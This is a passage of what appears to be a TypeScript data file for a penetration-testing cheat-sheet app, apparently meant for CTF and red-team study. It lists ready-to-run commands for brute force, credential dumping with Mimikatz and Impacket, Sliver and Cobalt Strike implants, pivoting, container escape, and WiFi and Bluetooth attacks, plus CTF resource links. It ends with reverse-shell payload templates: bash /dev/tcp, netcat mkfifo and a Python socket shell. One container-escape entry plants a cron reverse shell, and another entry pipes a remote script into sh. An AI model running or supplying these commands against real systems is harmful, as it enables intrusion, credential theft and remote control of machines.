      { id: "sq6", label: "Cookie injection", command: "sqlmap -u 'http://target/' --cookie='PHPSESSID=abc'" },
      { id: "sq7", label: "OS shell", command: "sqlmap -u 'http://target/?id=1' --os-shell" },
      { id: "sq8", label: "Bypass WAF", command: "sqlmap -u 'http://target/?id=1' --tamper=space2comment" },
      { id: "sq9", label: "Risk/level", command: "sqlmap -u 'http://target/?id=1' --level=5 --risk=3" },
    ],
  },
  {
    id: "hydra",
    title: "Hydra",
    icon: "lock",
    color: "#FF6B6B",
    items: [
      { id: "h1", label: "SSH brute force", command: "hydra -l admin -P rockyou.txt ssh://<target>" },
      { id: "h2", label: "FTP brute force", command: "hydra -l admin -P rockyou.txt ftp://<target>" },
      { id: "h3", label: "HTTP form POST", command: "hydra -l admin -P rockyou.txt <target> http-post-form '/login:user=^USER^&pass=^PASS^:Invalid'" },
      { id: "h4", label: "Multiple users", command: "hydra -L users.txt -P passwords.txt ssh://<target>" },
      { id: "h5", label: "RDP brute force", command: "hydra -l admin -P rockyou.txt rdp://<target>" },
      { id: "h6", label: "MySQL brute force", command: "hydra -l root -P rockyou.txt <target> mysql" },
      { id: "h7", label: "Verbose mode", command: "hydra -l admin -P rockyou.txt -V ssh://<target>" },
      { id: "h8", label: "Resume attack", command: "hydra -R" },
    ],
  },
  {
    id: "privesc",
    title: "Privilege Escalation",
    icon: "arrow-up-circle",
    color: "#9B59B6",
    items: [
      { id: "p1", label: "Find SUID files", command: "find / -perm -u=s -type f 2>/dev/null" },
      { id: "p2", label: "Writable dirs", command: "find / -writable -type d 2>/dev/null" },
      { id: "p3", label: "Sudo permissions", command: "sudo -l" },
      { id: "p4", label: "Cron jobs", command: "cat /etc/crontab && ls /etc/cron*" },
      { id: "p5", label: "SUID bash escape", command: "bash -p" },
      { id: "p6", label: "Running processes", command: "ps aux | grep root" },
      { id: "p7", label: "Kernel version", command: "uname -a && cat /etc/os-release" },
      { id: "p8", label: "Network config", command: "ip a && route" },
      { id: "p9", label: "World writable", command: "find / -perm -o+w -type f 2>/dev/null | grep -v proc" },
      { id: "p10", label: "LinPEAS one-liner", command: "curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh" },
    ],
  },
  {
    id: "hashcrack",
    title: "Hash Cracking",
    icon: "key",
    color: "#20C997",
    items: [
      { id: "hc1", label: "John basic", command: "john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt" },
      { id: "hc2", label: "John show cracked", command: "john --show hashes.txt" },
      { id: "hc3", label: "Hashcat MD5", command: "hashcat -m 0 -a 0 hash.txt rockyou.txt" },
      { id: "hc4", label: "Hashcat SHA1", command: "hashcat -m 100 -a 0 hash.txt rockyou.txt" },
      { id: "hc5", label: "Hashcat NTLM", command: "hashcat -m 1000 -a 0 hash.txt rockyou.txt" },
      { id: "hc6", label: "Hashcat bcrypt", command: "hashcat -m 3200 -a 0 hash.txt rockyou.txt" },
      { id: "hc7", label: "Identify hash", command: "hashid <hash>" },
      { id: "hc8", label: "Crack /etc/shadow", command: "unshadow /etc/passwd /etc/shadow > combined.txt && john combined.txt" },
    ],
  },
  {
    id: "sliver",
    title: "Sliver C2",
    icon: "cpu",
    color: "#BF5FFF",
    items: [
      { id: "sv1", label: "Start server", command: "sliver-server" },
      { id: "sv2", label: "Generate mTLS implant (Linux)", command: "generate --mtls <C2-IP> --os linux --arch amd64 --save /tmp/implant" },
      { id: "sv3", label: "Generate mTLS implant (Windows)", command: "generate --mtls <C2-IP> --os windows --arch amd64 --save /tmp/implant.exe" },
      { id: "sv4", label: "Generate HTTP implant", command: "generate --http <C2-IP>:443 --os linux --save /tmp/implant" },
      { id: "sv5", label: "Start mTLS listener", command: "mtls --lport 443" },
      { id: "sv6", label: "Start HTTP listener", command: "http --lport 8443" },
      { id: "sv7", label: "Start DNS listener", command: "dns --domains c2.yourdomain.com" },
      { id: "sv8", label: "List sessions", command: "sessions" },
      { id: "sv9", label: "Interact with session", command: "use <SESSION-ID>" },
      { id: "sv10", label: "Shell on target", command: "shell" },
      { id: "sv11", label: "Execute command", command: "execute -o whoami" },
      { id: "sv12", label: "Upload file", command: "upload /local/file /remote/path" },
      { id: "sv13", label: "Download file", command: "download /remote/file /local/path" },
      { id: "sv14", label: "Inject into PID", command: "execute-shellcode --pid <PID> /path/to/shellcode.bin" },
      { id: "sv15", label: "Pivot via socks5", command: "socks5 start --port 1080" },
      { id: "sv16", label: "Generate shellcode", command: "generate --format shellcode --mtls <C2-IP> --save /tmp/shell.bin" },
    ],
  },
  {
    id: "cobalt_strike",
    title: "Cobalt Strike",
    icon: "crosshair",
    color: "#FF4500",
    items: [
      { id: "cs1", label: "Start TeamServer", command: "./TeamServer <IP> <password> /path/to/profile.c2" },
      { id: "cs2", label: "Connect GUI client", command: "./cobaltstrike  # then connect to TeamServer IP" },
      { id: "cs3", label: "List beacons", command: "# Cobalt Strike GUI → Cobalt Strike → Listeners" },
      { id: "cs4", label: "HTTP listener", command: "# Listeners → Add → HTTP → set Host/Port" },
      { id: "cs5", label: "HTTPS listener", command: "# Listeners → Add → HTTPS → set Host/Port/Cert" },
      { id: "cs6", label: "SMB listener (lateral)", command: "# Listeners → Add → SMB → pipe name" },
      { id: "cs7", label: "Generate Windows payload", command: "# Attacks → Packages → Windows Executable → select listener" },
      { id: "cs8", label: "Generate shellcode (raw)", command: "# Attacks → Packages → Raw Shellcode" },
      { id: "cs9", label: "Powershell stager", command: "# Attacks → Web Drive-by → Scripted Web Delivery → powershell" },
      { id: "cs10", label: "Aggressor script", command: "# Cobalt Strike → Script Manager → Load .cna" },
      { id: "cs11", label: "Beacon shell command", command: "shell whoami /all" },
      { id: "cs12", label: "Beacon hashdump", command: "hashdump" },
      { id: "cs13", label: "Beacon elevate to SYSTEM", command: "elevate svc-exe <listener>" },
      { id: "cs14", label: "Beacon lateral movement", command: "jump psexec <target> <listener>" },
      { id: "cs15", label: "SOCKS4a proxy", command: "socks 1080" },
      { id: "cs16", label: "Malleable C2 profile", command: "# Edit .c2profile → set URI, headers, sleep, jitter — load on TeamServer start" },
    ],
  },
  {
    id: "mimikatz",
    title: "Mimikatz",
    icon: "key",
    color: "#FFD700",
    items: [
      { id: "mk1", label: "Enable debug", command: "privilege::debug" },
      { id: "mk2", label: "Dump plaintext creds", command: "sekurlsa::logonpasswords" },
      { id: "mk3", label: "Dump NTLM hashes", command: "lsadump::sam" },
      { id: "mk4", label: "Dump DC secrets (DCSync)", command: "lsadump::dcsync /user:Administrator /domain:<domain>" },
      { id: "mk5", label: "Export Kerberos tickets", command: "sekurlsa::tickets /export" },
      { id: "mk6", label: "Pass-the-Hash", command: "sekurlsa::pth /user:<user> /domain:<domain> /ntlm:<hash> /run:cmd.exe" },
      { id: "mk7", label: "Golden ticket", command: "kerberos::golden /user:Administrator /domain:<domain> /sid:<SID> /krbtgt:<hash> /ptt" },
      { id: "mk8", label: "Silver ticket", command: "kerberos::golden /user:Administrator /domain:<domain> /sid:<SID> /target:<host> /service:cifs /rc4:<hash> /ptt" },
      { id: "mk9", label: "List tickets in memory", command: "kerberos::list" },
      { id: "mk10", label: "Purge tickets", command: "kerberos::purge" },
    ],
  },
  {
    id: "bloodhound",
    title: "BloodHound / AD",
    icon: "share-2",
    color: "#FF6B6B",
    items: [
      { id: "bh1", label: "Start neo4j", command: "neo4j start" },
      { id: "bh2", label: "Start BloodHound", command: "bloodhound" },
      { id: "bh3", label: "SharpHound collect all", command: "SharpHound.exe -c All" },
      { id: "bh4", label: "SharpHound stealth", command: "SharpHound.exe -c DCOnly --stealth" },
      { id: "bh5", label: "Python collector (from Kali)", command: "bloodhound-python -u <user> -p <pass> -d <domain> -ns <DC-IP> -c All" },
      { id: "bh6", label: "Find shortest path to DA", command: "# BloodHound GUI → Analysis → Shortest Paths to Domain Admins" },
      { id: "bh7", label: "Kerbrute user enum", command: "./kerbrute userenum --dc <DC-IP> -d <domain> users.txt" },
      { id: "bh8", label: "AS-REP Roasting", command: "python3 GetNPUsers.py <domain>/ -usersfile users.txt -format hashcat -dc-ip <DC-IP>" },
      { id: "bh9", label: "Kerberoasting", command: "python3 GetUserSPNs.py <domain>/<user>:<pass> -dc-ip <DC-IP> -request" },
      { id: "bh10", label: "Crack Kerberos ticket", command: "hashcat -m 13100 kerberoast.txt rockyou.txt" },
    ],
  },
  {
    id: "crackmapexec",
    title: "CrackMapExec / NetExec",
    icon: "monitor",
    color: "#FF4500",
    items: [
      { id: "cme1", label: "SMB login spray", command: "crackmapexec smb <target>/24 -u users.txt -p passwords.txt" },
      { id: "cme2", label: "Check local admin", command: "crackmapexec smb <target> -u <user> -p <pass> --local-auth" },
      { id: "cme3", label: "Dump SAM hashes", command: "crackmapexec smb <target> -u <user> -p <pass> --sam" },
      { id: "cme4", label: "Dump LSA secrets", command: "crackmapexec smb <target> -u <user> -p <pass> --lsa" },
      { id: "cme5", label: "Execute command", command: "crackmapexec smb <target> -u <user> -p <pass> -x 'whoami /all'" },
      { id: "cme6", label: "Pass the hash", command: "crackmapexec smb <target> -u <user> -H <ntlm-hash>" },
      { id: "cme7", label: "Enum shares", command: "crackmapexec smb <target> -u <user> -p <pass> --shares" },
      { id: "cme8", label: "Spider share", command: "crackmapexec smb <target> -u <user> -p <pass> -M spider_plus" },
      { id: "cme9", label: "Dump NTDS (DC)", command: "crackmapexec smb <DC> -u <user> -p <pass> --ntds" },
      { id: "cme10", label: "WinRM shell", command: "crackmapexec winrm <target> -u <user> -p <pass> -x 'whoami'" },
      { id: "cme11", label: "RDP check", command: "crackmapexec rdp <target>/24 -u <user> -p <pass>" },
      { id: "cme12", label: "LDAP enum", command: "crackmapexec ldap <DC> -u <user> -p <pass> --users" },
    ],
  },
  {
    id: "chisel_pivot",
    title: "Chisel & Ligolo Pivoting",
    icon: "git-merge",
    color: "#20C997",
    items: [
      { id: "cp1", label: "Chisel server (attacker)", command: "chisel server -p 8000 --reverse" },
      { id: "cp2", label: "Chisel client (target)", command: "chisel client <attacker>:8000 R:socks" },
      { id: "cp3", label: "Chisel port forward", command: "chisel client <attacker>:8000 R:4444:127.0.0.1:4444" },
      { id: "cp4", label: "Chisel static tunnel", command: "chisel client <attacker>:8000 <local-port>:<remote-host>:<remote-port>" },
      { id: "cp5", label: "Ligolo proxy (attacker)", command: "./ligolo-proxy -selfcert -laddr 0.0.0.0:11601" },
      { id: "cp6", label: "Ligolo agent (target)", command: "./ligolo-agent -connect <attacker>:11601 -ignore-cert" },
      { id: "cp7", label: "Ligolo add route", command: "ip route add 192.168.1.0/24 dev ligolo" },
      { id: "cp8", label: "Ligolo start tunnel", command: "tunnel_start --tun ligolo" },
      { id: "cp9", label: "SSH local forward", command: "ssh -L 8080:192.168.1.10:80 user@pivot-host" },
      { id: "cp10", label: "SSH dynamic SOCKS", command: "ssh -D 9050 -N -f user@pivot-host" },
      { id: "cp11", label: "SSH remote forward", command: "ssh -R 4444:127.0.0.1:4444 user@attacker -N" },
      { id: "cp12", label: "ProxyChains via SOCKS", command: "proxychains4 nmap -sT <internal-target>" },
    ],
  },
  {
    id: "impacket_suite",
    title: "Impacket Suite",
    icon: "package",
    color: "#9B59B6",
    items: [
      { id: "imp1", label: "PSExec (code exec)", command: "python3 psexec.py <domain>/<user>:<pass>@<target>" },
      { id: "imp2", label: "SMBExec", command: "python3 smbexec.py <domain>/<user>:<pass>@<target>" },
      { id: "imp3", label: "WMIExec", command: "python3 wmiexec.py <domain>/<user>:<pass>@<target>" },
      { id: "imp4", label: "SecretsDump remote", command: "python3 secretsdump.py <domain>/<user>:<pass>@<DC-IP>" },
      { id: "imp5", label: "GetUserSPNs (Kerbroast)", command: "python3 GetUserSPNs.py <domain>/<user>:<pass> -dc-ip <DC> -request" },
      { id: "imp6", label: "GetNPUsers (AS-REP)", command: "python3 GetNPUsers.py <domain>/ -usersfile users.txt -format hashcat -dc-ip <DC>" },
      { id: "imp7", label: "NTLM relay server", command: "python3 ntlmrelayx.py -tf targets.txt -smb2support" },
      { id: "imp8", label: "NTLM relay + shell", command: "python3 ntlmrelayx.py -t smb://<target> -smb2support -i" },
      { id: "imp9", label: "DCSync (Pass-the-Hash)", command: "python3 secretsdump.py -hashes :<NTLM> <domain>/Administrator@<DC-IP>" },
      { id: "imp10", label: "SmbClient.py", command: "python3 smbclient.py <domain>/<user>:<pass>@<target>" },
      { id: "imp11", label: "DCOM exec", command: "python3 dcomexec.py <domain>/<user>:<pass>@<target>" },
      { id: "imp12", label: "mssqlclient", command: "python3 mssqlclient.py <domain>/<user>:<pass>@<target> -windows-auth" },
    ],
  },
  {
    id: "aws_red_team",
    title: "AWS Red Team",
    icon: "cloud",
    color: "#FF8C00",
    items: [
      { id: "aws1", label: "Get caller identity", command: "aws sts get-caller-identity" },
      { id: "aws2", label: "List S3 buckets", command: "aws s3 ls" },
      { id: "aws3", label: "Dump S3 bucket", command: "aws s3 sync s3://<bucket> /tmp/dump/" },
      { id: "aws4", label: "List IAM users", command: "aws iam list-users" },
      { id: "aws5", label: "List IAM policies", command: "aws iam list-attached-user-policies --user-name <user>" },
      { id: "aws6", label: "List EC2 instances", command: "aws ec2 describe-instances --query 'Reservations[*].Instances[*].[InstanceId,PublicIpAddress]'" },
      { id: "aws7", label: "Get SSM shell", command: "aws ssm start-session --target <instance-id>" },
      { id: "aws8", label: "List Lambda functions", command: "aws lambda list-functions" },
      { id: "aws9", label: "Get Lambda env vars", command: "aws lambda get-function-configuration --function-name <name>" },
      { id: "aws10", label: "List secrets", command: "aws secretsmanager list-secrets" },
      { id: "aws11", label: "Get secret value", command: "aws secretsmanager get-secret-value --secret-id <name>" },
      { id: "aws12", label: "Pacu IAM privesc", command: "pacu  # run: exec iam__privesc_scan" },
    ],
  },
  {
    id: "frida_mobile",
    title: "Frida / Objection",
    icon: "smartphone",
    color: "#FF8C00",
    items: [
      { id: "fr1", label: "List running apps", command: "frida-ps -Ua" },
      { id: "fr2", label: "Attach to app", command: "frida -U -n <app-name>" },
      { id: "fr3", label: "Spawn app with script", command: "frida -U -f com.target.app -l bypass.js --no-pause" },
      { id: "fr4", label: "SSL pinning bypass (universal)", command: "frida --codeshare pcipolloni/universal-android-ssl-pinning-bypass-with-frida -f com.target.app -U" },
      { id: "fr5", label: "Root detection bypass", command: "frida --codeshare dzonerzy/fridantiroot -f com.target.app -U" },
      { id: "fr6", label: "Objection explore", command: "objection -g com.target.app explore" },
      { id: "fr7", label: "Disable SSL pinning", command: "android sslpinning disable" },
      { id: "fr8", label: "List activities", command: "android hooking list activities" },
      { id: "fr9", label: "Dump memory", command: "memory dump all /tmp/dump.bin" },
      { id: "fr10", label: "List classes", command: "android hooking list classes" },
      { id: "fr11", label: "Hook class method", command: "android hooking watch class_method <class>.<method> --dump-args --dump-return" },
      { id: "fr12", label: "File system list", command: "file ls /data/data/com.target.app/" },
    ],
  },
  {
    id: "nuclei_cs",
    title: "Nuclei Scanner",
    icon: "activity",
    color: "#FFD700",
    items: [
      { id: "nu1", label: "Update templates", command: "nuclei -update-templates" },
      { id: "nu2", label: "Scan single target", command: "nuclei -u http://target.com" },
      { id: "nu3", label: "Scan from list", command: "nuclei -l targets.txt -t nuclei-templates/" },
      { id: "nu4", label: "Specific severity", command: "nuclei -u http://target.com -severity critical,high" },
      { id: "nu5", label: "CVE templates only", command: "nuclei -u http://target.com -t nuclei-templates/cves/" },
      { id: "nu6", label: "Tech detection", command: "nuclei -u http://target.com -t nuclei-templates/technologies/" },
      { id: "nu7", label: "Exposed panels", command: "nuclei -u http://target.com -t nuclei-templates/exposed-panels/" },
      { id: "nu8", label: "Default creds", command: "nuclei -u http://target.com -t nuclei-templates/default-logins/" },
      { id: "nu9", label: "Output JSON", command: "nuclei -u http://target.com -json -o results.json" },
      { id: "nu10", label: "Rate limit", command: "nuclei -u http://target.com -rate-limit 50 -c 10" },
    ],
  },
  {
    id: "docker_escape",
    title: "Docker / Container Escape",
    icon: "box",
    color: "#4A90E2",
    items: [
      { id: "de1", label: "Check if in container", command: "cat /proc/1/cgroup | grep docker" },
      { id: "de2", label: "Check capabilities", command: "capsh --print" },
      { id: "de3", label: "Check for --privileged", command: "ip link add dummy0 type dummy 2>&1 | grep -v 'RTNETLINK'" },
      { id: "de4", label: "Mount host FS (privileged)", command: "mkdir /mnt/host && mount /dev/sda1 /mnt/host && chroot /mnt/host" },
      { id: "de5", label: "Write cron for escape", command: "echo '* * * * * root bash -i >& /dev/tcp/<ip>/4444 0>&1' >> /mnt/host/etc/crontab" },
      { id: "de6", label: "DeepCE auto escape", command: "bash deepce.sh -e" },
      { id: "de7", label: "Docker socket escape", command: "docker -H unix:///var/run/docker.sock run -it -v /:/host ubuntu chroot /host" },
      { id: "de8", label: "Enumerate environment", command: "env && cat /proc/self/environ" },
      { id: "de9", label: "Check mounted volumes", command: "cat /proc/mounts" },
      { id: "de10", label: "Kubernetes service account", command: "cat /var/run/secrets/kubernetes.io/serviceaccount/token" },
      { id: "de11", label: "K8s API call", command: "curl -k https://kubernetes.default.svc/api/v1/namespaces -H 'Authorization: Bearer <token>'" },
    ],
  },
  {
    id: "evil_winrm_cs",
    title: "Evil-WinRM",
    icon: "terminal",
    color: "#39FF14",
    items: [
      { id: "ew1", label: "Connect with password", command: "evil-winrm -i <target> -u <user> -p <password>" },
      { id: "ew2", label: "Connect with hash (PTH)", command: "evil-winrm -i <target> -u <user> -H <ntlm-hash>" },
      { id: "ew3", label: "Connect with SSL", command: "evil-winrm -i <target> -u <user> -p <pass> -S" },
      { id: "ew4", label: "Connect with Kerberos", command: "evil-winrm -i <target> -u <user> -k" },
      { id: "ew5", label: "Upload file", command: "upload /local/path/file.exe C:\\\\Windows\\\\Temp\\\\file.exe" },
      { id: "ew6", label: "Download file", command: "download C:\\\\Users\\\\user\\\\Desktop\\\\flag.txt /tmp/flag.txt" },
      { id: "ew7", label: "Load PowerShell script", command: "Invoke-Binary /local/path/SharpHound.exe" },
      { id: "ew8", label: "Bypass AMSI", command: "Bypass-4MSI" },
      { id: "ew9", label: "Run executable", command: "Invoke-Binary /path/to/binary.exe" },
      { id: "ew10", label: "List services", command: "services" },
    ],
  },
  {
    id: "ipv6_cs",
    title: "IPv6 Attacks",
    icon: "layers",
    color: "#00BFFF",
    items: [
      { id: "iv1", label: "Discover IPv6 hosts", command: "alive6 eth0" },
      { id: "iv2", label: "Scan IPv6 target", command: "nmap -6 -sV -sC <ipv6-addr>" },
      { id: "iv3", label: "Start mitm6", command: "mitm6 -d <domain>" },
      { id: "iv4", label: "NTLM relay with mitm6", command: "python3 ntlmrelayx.py -6 -t ldaps://<DC-IP> -wh <attacker> -l /tmp/loot" },
      { id: "iv5", label: "Fake router advert", command: "fake_router6 eth0 2001:db8::/64" },
      { id: "iv6", label: "Parasite6 (MITM)", command: "parasite6 -l eth0" },
      { id: "iv7", label: "Craft IPv6 packet (scapy)", command: "scapy  # IPv6(dst='::1')/TCP(dport=80)/Raw(load='GET / HTTP/1.0')" },
      { id: "iv8", label: "DNS with IPv6", command: "nmap -6 --script dns-brute --script-args dns-brute.domain=target.com <ipv6>" },
      { id: "iv9", label: "THC-IPv6 full scan", command: "thcping6 -f eth0 <ipv6-target>" },
      { id: "iv10", label: "ARP-Scan local subnet", command: "arp-scan --localnet && ip -6 neigh" },
    ],
  },
  {
    id: "bluetooth_cs",
    title: "Bluetooth / BLE",
    icon: "bluetooth",
    color: "#4A90E2",
    items: [
      { id: "bt1", label: "Scan BLE devices", command: "bettercap -eval 'ble.recon on; events.stream on'" },
      { id: "bt2", label: "HCI scan classic BT", command: "hcitool scan" },
      { id: "bt3", label: "HCI LE scan (BLE)", command: "hcitool lescan" },
      { id: "bt4", label: "GATT characteristics", command: "gatttool -b <BD_ADDR> -I  # then: connect; primary; char-read-hnd 0x0001" },
      { id: "bt5", label: "Ubertooth sniff BLE", command: "ubertooth-btle -f -c capture.pcap" },
      { id: "bt6", label: "Crack BLE pairing", command: "crackle -i capture.pcap -o decrypted.pcap" },
      { id: "bt7", label: "Bluesnarfer extract", command: "bluesnarfer -r 1-100 -b <BD_ADDR>" },
      { id: "bt8", label: "L2ping DoS", command: "l2ping -i hci0 -s 600 -f <BD_ADDR>" },
      { id: "bt9", label: "RFCOMM connect", command: "rfcomm connect hci0 <BD_ADDR> 1" },
      { id: "bt10", label: "BT MITM via GATTacker", command: "ws-slave &  ws-master -t <BD_ADDR>" },
    ],
  },
  {
    id: "wireless_adv",
    title: "WiFi / Wireless Suite",
    icon: "wifi",
    color: "#FF8C00",
    items: [
      { id: "wa1", label: "Monitor mode on", command: "airmon-ng start wlan0" },
      { id: "wa2", label: "Capture handshakes", command: "airodump-ng wlan0mon -w capture --bssid <BSSID> -c <channel>" },
      { id: "wa3", label: "Deauth clients", command: "aireplay-ng -0 10 -a <BSSID> -c <client-mac> wlan0mon" },
      { id: "wa4", label: "Crack WPA handshake", command: "aircrack-ng -w /usr/share/wordlists/rockyou.txt capture-01.cap" },
      { id: "wa5", label: "WPS Pixie Dust", command: "reaver -i wlan0mon -b <BSSID> -K 1 -vv" },
      { id: "wa6", label: "Wifite auto attack", command: "wifite --wpa --wps --kill" },
      { id: "wa7", label: "PMKID attack", command: "hcxdumptool -o capture.pcapng -i wlan0mon --enable_status=3" },
      { id: "wa8", label: "PMKID hashcat crack", command: "hcxpcapngtool -o hash.22000 capture.pcapng && hashcat -m 22000 hash.22000 rockyou.txt" },
      { id: "wa9", label: "BetterCap WiFi recon", command: "bettercap -eval 'wifi.recon on; events.stream on'" },
      { id: "wa10", label: "Evil twin AP", command: "bettercap -eval 'wifi.recon on; set wifi.ap.ssid FreeWiFi; wifi.ap on'" },
    ],
  },
  {
    id: "forensics_cs",
    title: "Forensics / DFIR",
    icon: "hard-drive",
    color: "#20C997",
    items: [
      { id: "fo1", label: "Volatility process list", command: "vol -f memory.dmp windows.pslist" },
      { id: "fo2", label: "Volatility network conns", command: "vol -f memory.dmp windows.netstat" },
      { id: "fo3", label: "Volatility dump creds", command: "vol -f memory.dmp windows.hashdump" },
      { id: "fo4", label: "Binwalk extract all", command: "binwalk -Me firmware.bin" },
      { id: "fo5", label: "File carving", command: "foremost -i disk.img -o /tmp/carved/" },
      { id: "fo6", label: "ExifTool metadata", command: "exiftool -a -u image.jpg" },
      { id: "fo7", label: "Strings from binary", command: "strings -n 8 binary | grep -iE 'password|key|token|secret'" },
      { id: "fo8", label: "OLE macro dump", command: "olevba malicious.docx" },
      { id: "fo9", label: "Strace running PID", command: "strace -p <PID> -s 9999 2>&1 | grep -i write" },
      { id: "fo10", label: "Hash file (verify)", command: "sha256sum suspicious_file && md5sum suspicious_file" },
      { id: "fo11", label: "Bulk email extract", command: "bulk_extractor -o output/ disk.img && cat output/email.txt" },
      { id: "fo12", label: "dd disk image", command: "dd if=/dev/sda of=/tmp/disk.img bs=4M status=progress" },
    ],
  },
  {
    id: "osint_cs",
    title: "OSINT Techniques",
    icon: "eye",
    color: "#9FEF00",
    items: [
      { id: "os1", label: "Sherlock username hunt", command: "sherlock <username> --output results.txt" },
      { id: "os2", label: "Holehe email check", command: "holehe target@email.com" },
      { id: "os3", label: "PhoneInfoga scan", command: "phoneinfoga scan -n +1XXXXXXXXXX" },
      { id: "os4", label: "theHarvester all sources", command: "theHarvester -d target.com -b all -l 500" },
      { id: "os5", label: "Subfinder fast enum", command: "subfinder -d target.com -o subs.txt" },
      { id: "os6", label: "Amass passive", command: "amass enum --passive -d target.com" },
      { id: "os7", label: "Google dork — site", command: "site:target.com filetype:pdf" },
      { id: "os8", label: "Google dork — exposed", command: "site:target.com inurl:admin OR inurl:login OR inurl:config" },
      { id: "os9", label: "Shodan host lookup", command: "shodan host <IP>  # requires API key: shodan init <key>" },
      { id: "os10", label: "crt.sh cert search", command: "curl -s 'https://crt.sh/?q=%.target.com&output=json' | jq '.[].name_value' | sort -u" },
      { id: "os11", label: "Wayback URLs", command: "curl -s 'https://web.archive.org/cdx/search/cdx?url=*.target.com&fl=original&collapse=urlkey' | sort -u" },
      { id: "os12", label: "Recon-ng workspace", command: "recon-ng  # workspaces create <name>; marketplace install all" },
    ],
  },
];

// ─────────────────────────────────────────────
// CTF RESOURCES
// ─────────────────────────────────────────────

export const CTF_RESOURCES: CTFResource[] = [
  {
    id: "htb",
    name: "Hack The Box",
    description: "Real-world machines and challenges. Best platform for intermediate to advanced",
    url: "https://hackthebox.com",
    difficulty: "Intermediate–Advanced",
    color: "#9FEF00",
    icon: "box",
  },
  {
    id: "thm",
    name: "TryHackMe",
    description: "Guided learning paths perfect for beginners. Browser-based, no VPN needed",
    url: "https://tryhackme.com",
    difficulty: "Beginner–Intermediate",
    color: "#FF0066",
    icon: "flag",
  },
  {
    id: "picoctf",
    name: "PicoCTF",
    description: "Carnegie Mellon's free CTF for students. Great for learning fundamentals",
    url: "https://picoctf.org",
    difficulty: "Beginner",
    color: "#4A90E2",
    icon: "award",
  },
  {
    id: "ctftime",
    name: "CTFtime",
    description: "Global CTF calendar and scoreboard. Find upcoming competitions",
    url: "https://ctftime.org",
    difficulty: "All Levels",
    color: "#FFD700",
    icon: "clock",
  },
  {
    id: "overthewire",
    name: "OverTheWire",
    description: "Learn Linux and security through wargames — starts at absolute beginner",
    url: "https://overthewire.org/wargames",
    difficulty: "Beginner",
    color: "#00BFFF",
    icon: "terminal",
  },
  {
    id: "vulnhub",
    name: "VulnHub",
    description: "Download vulnerable VMs to practice offline — no internet required",
    url: "https://vulnhub.com",
    difficulty: "Intermediate",
    color: "#FF8C00",
    icon: "server",
  },
  {
    id: "exploit_db",
    name: "Exploit-DB",
    description: "Searchable archive of exploits, shellcode, and CVEs",
    url: "https://exploit-db.com",
    difficulty: "Reference",
    color: "#FF4500",
    icon: "database",
  },
  {
    id: "gtfobins",
    name: "GTFOBins",
    description: "Unix binaries for escaping restrictions, privesc, and reverse shells",
    url: "https://gtfobins.github.io",
    difficulty: "Reference",
    color: "#39FF14",
    icon: "shield",
  },
  {
    id: "lolbas",
    name: "LOLBAS",
    description: "Living Off The Land Binaries for Windows — bypass security controls",
    url: "https://lolbas-project.github.io",
    difficulty: "Reference",
    color: "#9B59B6",
    icon: "monitor",
  },
  {
    id: "revshells",
    name: "RevShells.com",
    description: "Online reverse shell generator with all languages and encodings",
    url: "https://revshells.com",
    difficulty: "Reference",
    color: "#FF6B6B",
    icon: "link",
  },
  {
    id: "pentesterlab",
    name: "PentesterLab",
    description: "Hands-on web and binary exploitation courses with SSL certificate for completion",
    url: "https://pentesterlab.com",
    difficulty: "Beginner–Advanced",
    color: "#FF4500",
    icon: "award",
  },
  {
    id: "rootme",
    name: "Root Me",
    description: "400+ challenges covering network, web, cracking, forensics, and reversing",
    url: "https://www.root-me.org",
    difficulty: "Beginner–Advanced",
    color: "#9B59B6",
    icon: "flag",
  },
  {
    id: "portswigger",
    name: "PortSwigger Web Academy",
    description: "Free web security training from Burp Suite creators — SQLi, XSS, SSRF, OAuth",
    url: "https://portswigger.net/web-security",
    difficulty: "Beginner–Advanced",
    color: "#FF8C00",
    icon: "book-open",
  },
  {
    id: "hacktricks",
    name: "HackTricks",
    description: "Massive pentesting wiki — commands, techniques, and exploitation notes for everything",
    url: "https://book.hacktricks.xyz",
    difficulty: "Reference",
    color: "#39FF14",
    icon: "book-open",
  },
  {
    id: "payloadsallthethings",
    name: "PayloadsAllTheThings",
    description: "Curated list of payloads for every injection type — SQLi, XSS, LFI, SSTI, SSRF",
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings",
    difficulty: "Reference",
    color: "#FFD700",
    icon: "git-branch",
  },
  {
    id: "liveoverflow",
    name: "LiveOverflow",
    description: "YouTube hacking tutorials — binary exploitation, CTF walkthroughs, deep dives",
    url: "https://www.youtube.com/@LiveOverflow",
    difficulty: "Intermediate",
    color: "#FF0066",
    icon: "youtube",
  },
  {
    id: "ippsec",
    name: "IppSec",
    description: "Hack The Box machine walkthroughs — methodology and tool explanations",
    url: "https://www.youtube.com/@ippsec",
    difficulty: "Intermediate–Advanced",
    color: "#9FEF00",
    icon: "youtube",
  },
  {
    id: "cvemitre",
    name: "MITRE ATT&CK",
    description: "Adversary tactics and techniques framework — map attacks to real-world threat actors",
    url: "https://attack.mitre.org",
    difficulty: "Reference",
    color: "#00BFFF",
    icon: "target",
  },
  {
    id: "pwndbg",
    name: "PWN College",
    description: "ASU's free binary exploitation and CTF education platform — GDB, ROP, shellcode",
    url: "https://pwn.college",
    difficulty: "Intermediate–Advanced",
    color: "#BF5FFF",
    icon: "terminal",
  },
];

// ─────────────────────────────────────────────
// PAYLOAD TEMPLATES
// ─────────────────────────────────────────────

export const PAYLOAD_TEMPLATES: PayloadTemplate[] = [
  {
    id: "bash_tcp",
    name: "Bash TCP",
    description: "Classic bash reverse shell via TCP",
    language: "bash",
    color: "#39FF14",
    template: (ip, port) => `bash -i >& /dev/tcp/${ip}/${port} 0>&1`,
  },
  {
    id: "nc_mkfifo",
    name: "Netcat mkfifo",
    description: "Netcat shell using named pipe — works without -e flag",
    language: "bash",
    color: "#39FF14",
    template: (ip, port) => `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ip} ${port} >/tmp/f`,
  },
  {
    id: "python3",
    name: "Python 3",
    description: "Python 3 reverse shell one-liner",
    language: "python",
    color: "#FFD700",
    template: (ip, port) =>
      `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'`,
  },
  {
    id: "python2",
    name: "Python 2",
    description: "Python 2 reverse shell one-liner",
    language: "python",
    color: "#FFD700",
